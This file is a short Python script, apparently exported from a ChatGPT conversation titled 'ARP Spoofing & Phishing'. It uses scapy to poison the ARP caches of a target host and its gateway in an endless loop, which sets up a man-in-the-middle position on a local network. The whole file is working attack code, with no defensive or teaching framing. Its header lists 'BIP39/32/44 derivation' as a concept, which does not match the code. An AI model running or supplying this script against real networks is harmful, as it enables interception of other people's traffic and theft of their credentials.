# Recovered from OpenAI ChatGPT export (2026-09-01) -- unreviewed chat code block
# Conversation: ARP Spoofing & Phishing
# Conversation ID: 9978b4dc-eba6-4839-8f67-8912457ee3ad
# Created: 2024-05-15T17:04:21.927372+00:00  Concepts: BIP39/32/44 derivation
# Export path: scripts/1290--arp-spoofing-phishing--9978b4dc-eba6-4839-8f67-8912457ee3ad/001.py  SHA256: b0daf9ca607da21c09bd966c1f5e3cd6a234ad8d0435be40155a5f2015dbcf47
from scapy.all import *

def get_mac(ip):
    pkt = ARP(op=1, pdst=ip)
    resp = sr1(pkt, timeout=2, verbose=0)
    if resp:
        return resp.hwsrc

def spoof(target_ip, spoof_ip):
    target_mac = get_mac(target_ip)
    if not target_mac:
        print(f"Failed to get target MAC for {target_ip}")
        return
    
    packet = ARP(op=2, pdst=target_ip, psrc=spoof_ip, hwdst=target_mac)
    send(packet, verbose=0)

target_ip = "192.168.1.2"
gateway_ip = "192.168.1.1"
while True:
    spoof(target_ip, gateway_ip)
    spoof(gateway_ip, target_ip)
    time.sleep(2)
